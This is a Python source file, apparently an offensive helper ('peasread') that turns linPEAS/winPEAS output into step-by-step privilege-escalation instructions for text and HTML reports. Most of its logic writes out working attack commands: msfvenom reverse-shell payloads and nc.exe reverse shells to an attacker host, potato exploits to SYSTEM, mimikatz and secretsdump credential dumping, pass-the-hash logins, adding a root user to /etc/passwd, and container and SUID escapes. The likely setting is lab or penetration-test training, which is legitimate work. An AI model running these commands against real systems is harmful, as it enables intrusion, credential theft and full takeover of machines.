            c['no_av'] = True
        if re.match(r'SeShutdownPrivilege\s*:\s*SE_PRIVILEGE_ENABLED', t):
            c['shutdown'] = True
        if _in(path, 'home folders found'):
            m = re.match(r'[A-Za-z]:\\Users\\([^\\:]+?)(?:\s+:.*)?$', t)
            if m and m.group(1).lower() not in DEFAULT_HOMES and m.group(1) not in c['homes']:
                c['homes'].append(m.group(1))
        if re.search(r'Access denied|Unable to enumerate|no cached sudo token', t, re.I) and path:
            failed.append(path[-1].lower())
    c['homes'] = [h for h in c['homes'] if h.lower() != c['user'].lower().split('\\')[-1]]
    seen = set()
    for key, cmd, why in MANUAL:
        if any(key in f for f in failed) and cmd not in seen:
            seen.add(cmd)
            c['manual'].append((cmd, why))
    return c


def _svc(evidence):
    for ev in evidence:
        m = SVC_LINE.match(ev.strip())
        if m:
            return m.group(1), m.group(2).strip()
    return '<service>', '<path to service exe>'


def _shell(lhost, lport, fmt='exe', out='shell.exe'):
    return 'msfvenom -p windows/x64/shell_reverse_tcp LHOST=%s LPORT=%s -f %s -o %s' % (lhost, lport, fmt, out)


def guide_for(lead, ctx):
    """What to do about one lead: {'title','tier','mins','run':[(where, text)],'ok','alt'}.
    where is 'kali', 'box' or 'note'."""
    w, ev = lead['what'], lead['evidence']
    L, P_ = ctx.get('lhost') or '<KALI_IP>', ctx.get('lport') or 443
    listen = ('kali', 'rlwrap nc -lvnp %s' % P_)
    restart = ('sc.exe is the real one: in PowerShell plain "sc" is Set-Content. No right to restart the service? '
               'shutdown /r /t 0  (auto-start services come back on boot)')
    g = {'title': w, 'tier': CHECK, 'mins': 15, 'run': [], 'ok': '', 'alt': ''}

    def set_(title=None, tier=None, mins=None, run=None, ok=None, alt=None):
        for k, v in (('title', title), ('tier', tier), ('mins', mins), ('run', run), ('ok', ok), ('alt', alt)):
            if v is not None:
                g[k] = v

    # ---- Windows
    if w.startswith('Token privilege '):
        priv = w.split()[-1]
        if priv in ('SeImpersonatePrivilege', 'SeAssignPrimaryTokenPrivilege'):
            set_('%s is enabled: potato to SYSTEM' % priv, QUICK, 5, [
                ('note', 'upload GodPotato-NET4.exe and nc.exe to C:\\Users\\Public'), listen,
                ('box', '.\\GodPotato-NET4.exe -cmd "cmd /c whoami"'),
                ('box', '.\\GodPotato-NET4.exe -cmd "C:\\Users\\Public\\nc.exe -e cmd.exe %s %s"' % (L, P_))],
                'whoami prints nt authority\\system, then the listener gets a SYSTEM shell',
                '.\\PrintSpoofer64.exe -i -c cmd   (needs the Print Spooler running), then SigmaPotato / JuicyPotatoNG')
        elif priv == 'SeBackupPrivilege':
            set_('SeBackupPrivilege: save the SAM and SYSTEM hives', QUICK, 10, [
                ('box', 'reg save hklm\\sam C:\\Users\\Public\\sam'), ('box', 'reg save hklm\\system C:\\Users\\Public\\system'),
                ('note', 'download both files to Kali'),
                ('kali', 'impacket-secretsdump -sam sam -system system LOCAL'),
                ('kali', 'evil-winrm -i <target> -u Administrator -H <NT hash>')],
                'secretsdump prints the local Administrator NT hash', 'on a DC: diskshadow + robocopy /b for ntds.dit')
        elif priv == 'SeDebugPrivilege':
            set_('SeDebugPrivilege: read lsass', QUICK, 10, [
                ('box', '.\\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "lsadump::sam" exit')],
                'NTLM hashes or cleartext passwords of logged-on users', 'migrate into a SYSTEM process (winlogon) instead')
        else:
            set_('%s is enabled' % priv, CHECK, 20, [('note', WIN_PRIVS[priv])])
    elif w == 'AlwaysInstallElevated is on':
        set_('AlwaysInstallElevated: any MSI installs as SYSTEM', QUICK, 5, [
            ('kali', _shell(L, P_, 'msi', 's.msi')), listen,
            ('box', 'msiexec /quiet /qn /i C:\\Users\\Public\\s.msi')], 'SYSTEM shell on the listener',
            'check both keys are 1: reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer  (and HKCU)')
    elif w == 'AutoLogon credentials':
        set_('AutoLogon password in the registry', QUICK, 5, [
            ('kali', "nxc smb <target> -u '<user>' -p '<password>'   # then winrm, rdp"),
            ('kali', "evil-winrm -i <target> -u '<user>' -p '<password>'"),
            ('box', 'runas /user:<user> cmd')], 'a logon as that user; check their groups',
            'reuse the password for every other user and host')
    elif w == 'Service binary you can overwrite':
        svc, exe = _svc(ev)
        names = [m.group(1) for m in (SVC_LINE.match(x.strip()) for x in ev) if m]
        set_('You can overwrite the binary of service %s' % svc, CHECK, 10, [
            ('box', 'reg query HKLM\\SYSTEM\\CurrentControlSet\\Services\\%s /v ObjectName' % svc),
            ('note', 'want ObjectName LocalSystem (or an admin account). A low service user is not a way up'),
            ('kali', _shell(L, P_)), listen,
            ('box', 'move "%s" "%s.bak"' % (exe, exe)),
            ('box', 'copy C:\\Users\\Public\\shell.exe "%s"' % exe),
            ('box', 'sc.exe stop %s' % svc), ('box', 'sc.exe start %s' % svc), ('note', restart)]
            + ([('note', 'same steps for: ' + ', '.join(names[1:]))] if len(names) > 1 else []),
            'the listener gets a shell as the service account',
            'service runs as a low user: it is not a way up, tick it off. Put the .bak back when done')
    elif w == 'Service you can modify':
        set_('You can reconfigure a service', QUICK, 5, [
            listen, ('box', 'sc.exe config <service> binpath= "C:\\Users\\Public\\nc.exe -e cmd.exe %s %s"' % (L, P_)),
            ('box', 'sc.exe stop <service>'), ('box', 'sc.exe start <service>')], 'SYSTEM shell on the listener (the service start "fails", that is fine)',
            'sc.exe qc <service> to read the old binpath first and put it back after')
    elif w == 'Unquoted service path':
        svc, exe = _svc(ev)
        set_('Unquoted service path (%s)' % svc, CHECK, 15, [
            ('box', 'sc.exe qc %s' % svc), ('box', 'icacls "<each folder that comes before a space in the path>"'),
            ('note', 'writable (M / F / W for your user or group)? drop shell.exe named after the word before the space:'),
            ('note', 'C:\\Program Files\\Foo Bar\\x.exe  ->  C:\\Program Files\\Foo.exe'),
            ('kali', _shell(L, P_)), ('box', 'sc.exe stop %s' % svc), ('box', 'sc.exe start %s' % svc), ('note', restart)],
            'shell as the service account', 'no writable folder in the path: dead end, tick it off')
    elif w == 'Writable executable or script candidate':
        set_('Programs and scripts you can overwrite', CHECK, 15, [
            ('note', 'only a way up when something more privileged runs the file. Match the folders against:'),
            ('box', 'reg query HKLM\\SYSTEM\\CurrentControlSet\\Services /s /v ImagePath | findstr /i "<folder>"'),
            ('box', 'reg query HKLM\\SYSTEM\\CurrentControlSet\\Services\\<service> /v ObjectName'),
            ('box', 'schtasks /query /fo LIST /v | findstr /i "TaskName Run.As Task.To.Run"'),
            ('note', 'a match that runs as SYSTEM or an admin: swap in shell.exe, then restart it or wait')],
            'a service or task, running as someone better than you, points at a file in the list',
            'nothing privileged runs them: tick it off')
    elif w == 'DLL hijack folder':
        set_('Service folder you can write (DLL hijack)', CHECK, 20, [
            ('note', 'slower than swapping the exe: do "overwrite the binary" first if it is listed above'),
            ('kali', _shell(L, P_, 'dll', 'x.dll')),
            ('note', 'name it after a DLL the program fails to load (Procmon: NAME NOT FOUND), restart the service')],
            'shell as the service account', '')
    elif w == 'PowerShell history file':
        f = re.search(r'PS history file:\s*(.+)$', ev[0]) if ev else None
        set_('PowerShell history file', QUICK, 2, [('box', 'type "%s"' % (f.group(1).strip() if f else '<file>'))],
             'passwords, -Credential lines, hostnames', 'read the history of every other user you can')
    elif w.startswith('Stored credentials'):
        set_(tier=QUICK, mins=5, run=[('note', 'read the file or entry shown, then try the password for every user and service')],
             ok='a password that logs on somewhere')
    # ---- Linux
    elif w == 'sudo rule':
        set_('sudo rule you can use', QUICK, 5, [
            ('box', 'sudo -l'), ('note', 'look the binary up: https://gtfobins.github.io  (Sudo section), run its one-liner'),
            ('note', '(ALL : ALL) ALL with a known password:  sudo su')], 'id prints uid=0(root)',
            'env_keep LD_PRELOAD in sudo -l: build a preload .so. A script you can edit: add /bin/bash to it')
    elif w.startswith('You are in the '):
        grp = w.split()[4]
        fast = grp in ('docker', 'disk', 'shadow')
        set_(tier=QUICK if fast or grp in ('lxd', 'lxc') else CHECK, mins=5 if fast else 15)
        if grp == 'docker':
            set_(run=[('box', 'docker images'), ('box', 'docker run -v /:/mnt --rm -it <image> chroot /mnt sh')],
                 ok='root shell on the host filesystem', alt='no image: docker load one from a tar you bring from Kali')
        elif grp in ('lxd', 'lxc'):
            set_(run=[('note', 'bring an alpine image tar from Kali (lxd-alpine-builder)'),
                      ('box', 'lxc image import alpine.tar.gz --alias a && lxc init a x -c security.privileged=true'),
                      ('box', 'lxc config device add x d disk source=/ path=/mnt/root recursive=true && lxc start x && lxc exec x /bin/sh')],
                 ok='root inside the container, host disk at /mnt/root', alt='lxd init --auto if it complains about storage')
        elif grp == 'disk':
            set_(run=[('box', 'df -h /'), ('box', 'debugfs <device from df>'),
                      ('note', 'inside debugfs:  cat /etc/shadow   cat /root/.ssh/id_rsa   cat /root/proof.txt')],
                 ok='you read root-only files')
        elif grp == 'shadow':
            set_(run=[('box', 'cat /etc/shadow'), ('kali', 'hashcat -m 1800 hash.txt /usr/share/wordlists/rockyou.txt')],
                 ok='a cracked password, then su')
        else:
            set_(run=[('box', ROOT_GROUPS[grp])])
    elif w.startswith('PEAS check: '):
        q = w[12:].lower()
        set_(tier=QUICK, mins=5, run=[('note', ASK.get(q, 'read the line above'))])
        if q == 'writable passwd file':
            set_('/etc/passwd is writable: add a root user', run=[
                ('box', 'echo "r00t:$(openssl passwd -1 pass123):0:0:root:/root:/bin/bash" >> /etc/passwd'),
                ('box', 'su r00t      # password: pass123')], ok='id prints uid=0')
    elif w == 'Writable container socket':
        set_(tier=QUICK, mins=5, run=[('box', lead['next'])], ok='root shell on the host filesystem')
    elif w == 'SUID/SGID binary worth a look':
        set_('SUID binaries worth a look', CHECK, 10, [
            ('note', 'known binary: https://gtfobins.github.io  (SUID section), run its one-liner'),
            ('box', 'strings <binary> | less'), ('note', 'custom binary that calls a command without a full path (e.g. "service", "cat"):'),
            ('box', 'cd /tmp; echo "/bin/bash -p" > <command>; chmod +x <command>; PATH=/tmp:$PATH <binary>')],
            'id shows euid=0(root)', 'ltrace / strace it to see what it opens and runs')
    elif w == 'File capability':
        set_('File with a dangerous capability', QUICK, 5, [
            ('box', "<python path> -c 'import os; os.setuid(0); os.system(\"/bin/bash\")'"),
            ('note', 'not python: https://gtfobins.github.io  (Capabilities section)')], 'id prints uid=0(root)')
    elif w == 'Writable file outside your home':
        set_('Files you can write outside your home', CHECK, 10, [
            ('box', 'ls -la <file>'), ('note', 'does root run or read it? (cron, a service, a script root sources, authorized_keys)'),
            ('box', "echo 'chmod u+s /bin/bash' >> <script root runs>     # then: /bin/bash -p")],
            '/bin/bash gets the s bit, bash -p gives euid=0', 'watch with ./pspy64 to see whether anything runs it')
    elif w == 'Cron job':
        set_('Cron jobs that are not stock', CHECK, 15, [
            ('box', 'ls -la <script> <its folder>'),
            ('box', "echo 'chmod u+s /bin/bash' >> <script>     # wait for the job, then: /bin/bash -p"),
            ('note', 'script not writable: is its folder? does it call something by relative path or use a wildcard (tar *)?')],
            '/bin/bash gets the s bit after the job runs', './pspy64 shows what really runs and when')
    elif w == 'SSH private key you can read':
        m = re.search(r'id_rsa (.+)@<ip>', lead.get('next') or '')
        users = [u for u in (m.group(1).split('|') if m else []) if u not in ('root', '<user>')]
        set_(tier=QUICK, mins=5, run=[
            ('note', 'copy the key to Kali as id_rsa'), ('kali', 'chmod 600 id_rsa'),
            ('kali', 'for u in %s; do ssh -i id_rsa -o BatchMode=yes $u@<target> id; done' % ' '.join(['root'] + users))],
            ok='id output for one of the users: that is who the key belongs to',
             alt='key asks for a passphrase: ssh2john id_rsa > h; john h --wordlist=rockyou.txt')
    elif w in ('Password-like line in a history file', 'Password in a config or log'):
        set_(tier=QUICK, mins=5, run=[('box', 'su - <user>      # try it for root and every user with a shell'),
                                      ('box', 'sudo -l'), ('note', 'also ssh, the database and the web admin login')],
             ok='a logon as someone else', alt='looks like a hash: crack it with hashcat / john')
    elif w == 'NFS export with no_root_squash':
        set_(tier=CHECK, mins=15, run=[
            ('box', 'cp /bin/bash <export>/b'), ('kali', 'sudo mount -t nfs <target>:<export> /mnt && sudo chown root:root /mnt/b && sudo chmod +s /mnt/b'),
            ('box', '<export>/b -p')], ok='euid=0(root)', alt='port 2049 filtered from Kali: forward it through your tunnel first')
    elif w == 'Service listening on localhost only':
        ports = sorted({m for e_ in ev for m in re.findall(r'(?:127\.0\.0\.\d+|::1\]?):(\d+)', e_)}, key=int)
        p = ports[0] if ports else '<port>'
        set_('Services on localhost only: %s' % ', '.join(ports), CHECK, 15, [
            ('box', 'curl -s 127.0.0.1:%s | head' % p),
            ('kali', 'ssh -L %s:127.0.0.1:%s <user>@<target>      # or chisel / ligolo' % (p, p)),
            ('note', 'then browse http://127.0.0.1:%s from Kali: default creds, a known exploit for the app' % p)],
            'an internal app, often running as root', '')
    elif w in ('File someone put there', "Readable file in another user's home"):
        set_(tier=CHECK, mins=5, run=[('box', 'cat <file>'), ('note', 'look for passwords, keys, scripts that root runs')])
    elif w == 'Other users who can reach root':
        set_(tier=CHECK, mins=0, run=[('note', lead['next'])])
    elif lead.get('next'):
        set_(run=[('note', lead['next'])])
    return g


def group_evidence(lead, cap):
    """Evidence lines for display. Long file lists collapse to their folders."""
    ev = lead['evidence']
    if lead['what'] == 'Writable executable or script candidate' and len(ev) > cap:
        dirs, order = {}, []
        for line in ev:
            m = re.search(r'"([^"]+)"', line)
            d, f = os.path.split(m.group(1).replace('\\', '/')) if m else ('', line)
            d = d.replace('/', '\\')
            if d not in dirs:
                dirs[d] = []
                order.append(d)
            dirs[d].append(f)
        order.sort(key=lambda d: -len(dirs[d]))
        rows = ['%s\\  (%d: %s%s)' % (d, len(dirs[d]), ', '.join(dirs[d][:3]), ', ...' if len(dirs[d]) > 3 else '')
                for d in order]
        return rows[:cap], max(0, len(rows) - cap), 'folders'
    return ev[:cap], max(0, len(ev) - cap), 'lines'


def pointers(ctx, leads):
    """Context that is not a way up by itself but decides what you do next."""
    out = []
    titles = {l['what'] for l in leads}
    if ctx['autologon_user'] and not ctx['autologon_pass'] and 'AutoLogon credentials' not in titles:
        out.append(('AutoLogon is set for %s but the password is not readable from here. It is in the LSA secrets: '
                    'once you are SYSTEM run' % ctx['autologon_user'],
                    '.\\mimikatz.exe "privilege::debug" "token::elevate" "lsadump::secrets" exit'))
    if ctx['joined'] or (ctx['domain'] and ctx['os_family'] == 'windows'):
        out.append(('Domain-joined%s. After SYSTEM, dump every logon and reuse it on the other hosts'
                    % (' (%s)' % ctx['domain'] if ctx['domain'] else ''),
                    '.\\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "lsadump::sam" exit'))
    if ctx['homes']:
        out.append(('Other users on this box: %s. Try every password you find against them' % ', '.join(ctx['homes'][:8]), ''))
    if ctx['no_av']:
        out.append(('No antivirus detected: nc.exe, mimikatz.exe and msfvenom payloads run as they are', ''))
    for cmd, why in ctx['manual']:
        out.append(('PEAS could not run this check, do it by hand (%s)' % why, cmd))
    return out


def build_brief(meta):
    """Everything the three outputs show above the raw PEAS lines."""
    ctx = meta.get('ctx') or find_context(Tree())
    meta.setdefault('ctx', ctx)
    items = []
    for l in meta.get('leads', []):
        g = guide_for(l, ctx)
        g['lead'] = l
        items.append(g)
    items.sort(key=lambda g: (g['tier'] != QUICK, g['lead']['rank']))
    for n, g in enumerate(items, 1):
        g['n'] = n
    tested, rest = cve_line(meta.get('cve', []))
    refs = [r for r in meta.get('cve_refs', []) if not any(r in x for x in tested + rest)]
    fam = ctx['os_family'] or ('windows' if meta.get('tool') == 'winPEAS' else 'linux')
    who = [x for x in (meta.get('tool'),
                       '.'.join(x for x in (ctx['host'], ctx['domain']) if x),
                       'user ' + ctx['user'] if ctx['user'] else '',
                       (ctx['os'] + (' build ' + ctx['build'] if ctx['build'] else '')).strip()) if x]
    return {'items': items, 'quick': sum(1 for g in items if g['tier'] == QUICK),
            'check': sum(1 for g in items if g['tier'] == CHECK),
            'tested': tested, 'rest': rest, 'refs': refs, 'who': who, 'family': fam,
            'pointers': pointers(ctx, meta.get('leads', [])), 'stuck': STUCK[fam],
            'notes': meta.get('notes', []), 'age': meta.get('age', '')}


def verdict(brief):
    parts = []
    if brief['quick']:
        parts.append('%d quick win%s' % (brief['quick'], '' if brief['quick'] == 1 else 's'))
    if brief['check']:
        parts.append('%d to check' % brief['check'])
    if not parts:
        parts.append('no usual way up found: work the "if you are stuck" list')
    n = len(brief['tested']) + len(brief['rest']) + len(brief['refs'])
    if n:
        parts.append('%d CVE match%s (last resort)' % (n, '' if n == 1 else 'es'))
    return ' | '.join(parts)


def lead_time(g):
    return '%s ~%d min' % (g['tier'], g['mins']) if g['mins'] else g['tier']


PROMPT = {'kali': 'kali$ ', 'box': 'box>  ', 'note': ''}


def brief_lines(brief, width=130, cap=3):
    """The brief as (kind, text) rows, shared by the screen and the text report."""
    out = []
    section = None
    for g in brief['items']:
        if g['tier'] != section:
            section = g['tier']
            out.append(('sect', 'START HERE' if section == QUICK else 'THEN CHECK THESE'))
        out.append(('head', '%2d. %s' % (g['n'], g['title']), lead_time(g)))
        rows, more, unit = group_evidence(g['lead'], cap)
        for ev in rows:
            out.append(('ev', ev if len(ev) <= width else ev[:width - 3] + '...'))
        if more:
            out.append(('more', '+%d more %s in the report' % (more, unit)))
        for where, text in g['run']:
            out.append((where, text))
        if g['ok']:
            out.append(('ok', g['ok']))
        if g['alt']:
            out.append(('alt', g['alt']))
    if not brief['items']:
        out.append(('sect', 'NO USUAL WAY UP MATCHED'))
        out.append(('note', 'read the 95% and [RED] lines, then work the list below'))
    for n in brief['notes']:
        out.append(('warn', n))
    if brief['pointers']:
        out.append(('sect', 'KEEP IN MIND'))
        for text, cmd in brief['pointers']:
            out.append(('point', text))
            if cmd:
                out.append(('box', cmd))
    if brief['tested'] or brief['rest'] or brief['refs']:
        out.append(('sect', 'LAST RESORT: kernel / CVE version matches (try everything above first)'))
        if brief['tested']:
            out.append(('ktest', 'PEAS tested, says vulnerable: ' + ', '.join(brief['tested'])))
        if brief['rest']:
            out.append(('kver', 'version match only, not tested: ' + ', '.join(brief['rest'])))
        if brief['refs']:
            out.append(('kver', 'named in flagged lines: ' + ', '.join(brief['refs'])))
    return out


def stuck_lines(brief):
    return [('sect', 'IF YOU ARE STUCK: what PEAS does not do for you%s' % (' (PowerShell)' if brief['family'] == 'windows' else ''))] + \
           [('stuck', cmd, why) for cmd, why in brief['stuck']]


def leftovers(crit, red):
    """What the rules did not turn into a lead: the other 95% lines, and [RED] counted per section."""
    other = [(p, e) for p, e in crit if not e.get('_cve')
             and 'linpeas' not in e['clean_text'].lower() and 'sed -E s,' not in e['clean_text']]
    counts = {}
    for p, e in red:
        k = fmt_path(p[:2])
        counts[k] = counts.get(k, 0) + 1
    return other, sorted(counts.items(), key=lambda kv: -kv[1])


def other_crit(meta, crit, red):
    """95% lines that no lead and no CVE bucket already shows."""
    used = [x for l in meta.get('leads', []) for x in l['evidence']]
    return [(p, e) for p, e in leftovers(crit, red)[0] if not any(e['clean_text'].strip() in x for x in used)]


def cve_line(cve):
    tested = [c for c in cve if c['tested']]
    rest = [c for c in cve if not c['tested']]
    fmt = lambda c: c['id'] + (' (%s)' % c['name'] if c['name'] else '')
    return [fmt(c) for c in tested], [fmt(c) for c in rest]


# --------------------------------------------------------------------- outputs
def count_sections(node_map):
    n = 0
    for node in node_map.values():
        n += 1 + count_sections(node['sections'])
    return n


def fmt_path(path):
    return ' > '.join(path)


LABEL = {'ev': 'seen   ', 'more': '       ', 'kali': 'kali$  ', 'box': 'box>   ', 'note': 'note   ',
         'ok': 'works  ', 'alt': 'else   ', 'ktest': '', 'kver': ''}
TINT = {'ev': '0', 'more': '2', 'kali': '96', 'box': '96', 'note': '2', 'ok': '32', 'alt': '33',
        'ktest': '31', 'kver': '2'}


def render_rows(rows, on=False, width=0):
    """(kind, text) rows -> printable lines. Prose wraps to width; commands are never cut or wrapped."""
    import textwrap
    out = []

    def wrap(text, indent):
        if not width or len(text) + indent <= width:
            return [text]
        return textwrap.wrap(text, max(30, width - indent), break_long_words=False, break_on_hyphens=False) or [text]

    for row in rows:
        kind, text = row[0], row[1]
        if kind == 'sect':
            out.append('')
            out.append(_c('1;95', ' ' + text, on))
        elif kind == 'head':
            tier = row[2]
            out.append('')
            out.append('%s  %s' % (_c('1', text, on), _c('1;92' if tier.startswith(QUICK) else '1;93', '[' + tier + ']', on)))
        elif kind == 'warn':
            out.append(_c('33', '  ! ' + text, on))
        elif kind == 'point':
            if out and out[-1].strip() and 'KEEP IN MIND' not in out[-1]:
                out.append('')                         # a gap between pointers, so each reads on its own
            out.extend(('  - ' if i == 0 else '    ') + part for i, part in enumerate(wrap(text, 4)))
        elif kind == 'stuck':
            out.append('      %s' % _c('96', text, on))
            out.append(_c('2', '          ' + row[2], on))
        else:
            parts = [text] if kind in ('kali', 'box', 'ev') else wrap(text, 13)
            for i, part in enumerate(parts):
                out.append('      %s%s' % (_c('2', LABEL[kind] if i == 0 else ' ' * 7, on), _c(TINT[kind], part, on)))
    return out


def _c(code, s, on):
    return '\x1b[%sm%s\x1b[0m' % (code, s) if on else s


def write_text(dest, meta, tree, crit, red):
    out = []
    o = out.append
    o('peasread %s - %s' % (__version__, meta['input']))
    o('Tool: %s   Format: %s   Encoding: %s' % (meta['tool'], meta['format'], meta['encoding']))
    o('Sections: %d   Lines: %d   Coloured: %d' % (meta['sections'], meta['lines'], meta['colored']))
    o("Tags:  [95%] red-on-yellow = 95% privesc vector    [RED] = take a look")
    o("Quick: grep -F '[95%%]' %s      grep -F '[RED]' %s" % (meta['name'], meta['name']))
    for w in meta['warnings']:
        o('!! ' + w)
    o('')
    brief = meta.get('brief') or build_brief(meta)
    o('')
    o('=' * 28 + ' WHAT TO DO NEXT ' + '=' * 28)
    o('  ' + ' | '.join(brief['who']))
    o('  ' + verdict(brief))
    out.extend(render_rows(brief_lines(brief, width=400, cap=40) + stuck_lines(brief)))
    o('')
    o('  ' + TIMEBOX)
    o('')
    o('=' * 30 + ' PEAS COLOUR FLAGS ' + '=' * 26)
    if not crit and not red:
        o('(none tagged)' if meta['colored'] else '(no colour codes - severity unknown)')
    for path, e in crit + red:
        o('%s %s :: %s' % (TAG[e['severity']], fmt_path(path), e['clean_text'].strip()))
    o('')
    o('=' * 30 + ' FULL OUTPUT ' + '=' * 31)

    def walk(node_map, depth):
        for title, node in node_map.items():
            mark = {0: '\n######## %s ########', 1: '\n==== %s ====', 2: '\n-- %s --'}[min(depth, 2)]
            o(mark % title)
            for e in node['lines']:
                o('%-6s%s' % (TAG.get(e['severity'], ''), e['clean_text']))
            for i in node['infos']:
                o('      -> ' + i)
            walk(node['sections'], depth + 1)

    walk(tree.root, 0)
    with open(dest, 'w', encoding='utf-8') as f:
        f.write('\n'.join(out) + '\n')


def _line_html(e):
    parts = []
    for cls, text in segments(e['raw_text']):
        t = html.escape(text)
        parts.append('<span class="%s">%s</span>' % (cls, t) if cls else t)
    sev = e['severity']
    badge = ('<b class="tag t95">95%</b>' if sev == '95%' else
             '<b class="tag tred">RED</b>' if sev == 'red' else '')
    return '<div class="ln%s">%s%s</div>' % (' hit' if sev else '', badge, ''.join(parts))


def _subtree_hits(node):
    c = sum(1 for e in node['lines'] if e['severity'] == '95%')
    r = sum(1 for e in node['lines'] if e['severity'] == 'red')
    for child in node['sections'].values():
        cc, rr = _subtree_hits(child)
        c, r = c + cc, r + rr
    return c, r


def write_html(dest, meta, tree, crit, red):
    ids = {}
    counter = [0]
    body = []

    def walk(node_map, prefix):
        for title, node in node_map.items():
            counter[0] += 1
            sid = 's%d' % counter[0]
            ids[prefix + (title,)] = sid
            c, r = _subtree_hits(node)
            badges = (('<b class="tag t95">%d&times;95%%</b>' % c if c else '') +
                      ('<b class="tag tred">%d&times;RED</b>' % r if r else ''))
            body.append('<details id="%s"><summary>%s%s</summary><div class="bd">'
                        % (sid, html.escape(title), badges))
            body.extend(_line_html(e) for e in node['lines'])
            if node['infos']:
                links = []
                for i in node['infos']:
                    if re.match(r'https?://', i):
                        links.append('<a href="%s" target="_blank" rel="noopener noreferrer">%s</a>'
                                     % (html.escape(i, quote=True), html.escape(i)))
                    else:
                        links.append(html.escape(i))
                body.append('<div class="infos">' + '<br>'.join(links) + '</div>')
            walk(node['sections'], prefix + (title,))
            body.append('</div></details>')

    walk(tree.root, ())
    top = []
    for path, e in crit + red:
        sid = ids.get(path, '')
        top.append('<li><b class="tag %s">%s</b> <a class="path" href="#%s">%s</a><br>'
                   '<span class="find">%s</span></li>'
                   % ('t95' if e['severity'] == '95%' else 'tred',
                      '95%' if e['severity'] == '95%' else 'RED',
                      sid, html.escape(fmt_path(path)), html.escape(e['clean_text'].strip())))
    if not top:
        top.append('<li>%s</li>' % ('Nothing tagged red or red-on-yellow.' if meta['colored']
                                    else 'No colour codes in this capture - severity unknown.'))
    brief = meta.get('brief') or build_brief(meta)
    esc = html.escape

    def cmd_html(where, text):
        if where == 'note':
            return '<div class="say">%s</div>' % esc(text)
        return ('<div class="cmd"><span class="pr">%s</span><code>%s</code><button class="cp" type="button">copy</button></div>'
                % ('kali$' if where == 'kali' else 'box&gt;', esc(text)))

    cards, section = [], None
    for g in brief['items']:
        if g['tier'] != section:
            section = g['tier']
            cards.append('<h3 class="%s">%s</h3>' % ('hq' if section == QUICK else 'hc',
                                                   'Start here' if section == QUICK else 'Then check these'))
        rows, more, unit = group_evidence(g['lead'], 12)
        ev = ''.join('<div class="find">%s</div>' % esc(x) for x in rows)
        if more:
            ev += '<div class="find mut">+%d more %s: use the filter on the full output</div>' % (more, unit)
        cards.append(
            '<article class="lead %s" data-k="%s"><header><label><input type="checkbox" class="done" title="tick when done or dead">'
            '<span class="n">%d</span><b>%s</b></label><span class="tier">%s</span></header>%s%s%s%s</article>'
            % ('quick' if g['tier'] == QUICK else 'check', esc(g['lead']['what'], quote=True), g['n'], esc(g['title']),
               esc(lead_time(g)), ev, ''.join(cmd_html(w, t) for w, t in g['run']),
               '<div class="ok"><b>Works when:</b> %s</div>' % esc(g['ok']) if g['ok'] else '',
               '<div class="alt"><b>If not:</b> %s</div>' % esc(g['alt']) if g['alt'] else ''))
    if not cards:
        cards.append('<p>Nothing matched the usual ways up. Read the 95% and RED lines, then work the stuck list.</p>')
    cards.extend('<p class="warn">%s</p>' % esc(n) for n in brief['notes'])
    keep = ''
    if brief['pointers']:
        keep = '<section class="keep"><h2>Keep in mind</h2>%s</section>' % ''.join(
            '<div class="pt">%s%s</div>' % (esc(t), cmd_html('box', c) if c else '') for t, c in brief['pointers'])
    kern = ''
    if brief['tested'] or brief['rest'] or brief['refs']:
        kern = '<p class="kern"><b>Last resort: kernel / CVE version matches.</b> Try everything above first. %s%s%s</p>' % (
            'Tested vulnerable: %s. ' % esc(', '.join(brief['tested'])) if brief['tested'] else '',
            'Version match only: %s. ' % esc(', '.join(brief['rest'])) if brief['rest'] else '',
            'Named in flagged lines: %s.' % esc(', '.join(brief['refs'])) if brief['refs'] else '')
    stuck = ''.join('<div class="pt">%s%s</div>' % (esc(why), cmd_html('box', cmd)) for cmd, why in brief['stuck'])
    other = other_crit(meta, crit, red)
    high = ''
    if other:
        high = '<section><h2 class="high">Other lines PEAS marked 95%%</h2><ol>%s</ol></section>' % ''.join(
            '<li><b class="tag t95">95%%</b> <span class="path">%s</span><br><span class="find">%s</span></li>'
            % (esc(fmt_path(pth)), esc(e['clean_text'].strip())) for pth, e in other)
    warn = ''.join('<p class="warn">%s</p>' % esc(w) for w in meta['warnings'])
    if meta.get('stale'):
        warn += '<p class="warn">This capture is %s old. Check it is from the box you are on.</p>' % esc(meta['age'])
    page = TEMPLATE.format(
        title=esc('peasread - ' + meta['name_in']), name=esc(meta['name_in']),
        file=esc(meta['input']), modified=esc(meta.get('modified', 'unknown')), age=esc(meta.get('age', '')),
        who=esc(' · '.join(brief['who'])), verdict=esc(verdict(brief)), timebox=esc(TIMEBOX),
        lhost=esc(meta['ctx'].get('lhost') or 'not found: replace <KALI_IP>'), lport=meta['ctx'].get('lport', 443),
        fmt=esc(meta['format']), enc=esc(meta['encoding']),
        sections=meta['sections'], lines=meta['lines'], ncrit=len(crit), nred=len(red),
        high=high, warn=warn, first='\n'.join(cards), keep=keep, kern=kern, stuck=stuck,
        top='\n'.join(top), body='\n'.join(body), version=__version__)
    with open(dest, 'w', encoding='utf-8') as f:
        f.write(page)


TEMPLATE = """<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>{title}</title>
<style>
:root{{--bg:#0e1015;--card:#161a22;--line:#262c38;--fg:#d7dbe2;--mut:#8a93a3;--y:#572684;--yr:#f6e9ff;--q:#3ddc84;--c:#ffcf5c;--cmd:#7fe3f0}}
*{{box-sizing:border-box}}
body{{margin:0 auto;max-width:1300px;background:var(--bg);color:var(--fg);font:14px/1.5 system-ui,sans-serif;padding:16px 20px 60px}}
h1{{font-size:20px;margin:0 0 4px}} h2{{font-size:15px;margin:18px 0 8px}}
h3{{font-size:12px;letter-spacing:.08em;text-transform:uppercase;margin:16px 0 6px}} .hq{{color:var(--q)}} .hc{{color:var(--c)}}
.meta{{color:var(--mut);font-size:12.5px}} .mut{{color:var(--mut)}}
.verdict{{font-size:17px;font-weight:700;margin:10px 0 2px}}
.warn{{background:#3a2a10;border:1px solid #7a5a1a;color:#ffd99a;padding:8px 10px;border-radius:6px;margin:8px 0}}
.bar{{position:sticky;top:0;z-index:2;background:var(--bg);padding:10px 0;display:flex;flex-wrap:wrap;gap:8px;align-items:center;border-bottom:1px solid var(--line)}}
.bar input{{flex:1 1 260px;min-width:0;background:var(--card);color:var(--fg);border:1px solid var(--line);border-radius:6px;padding:6px 10px;font:inherit}}
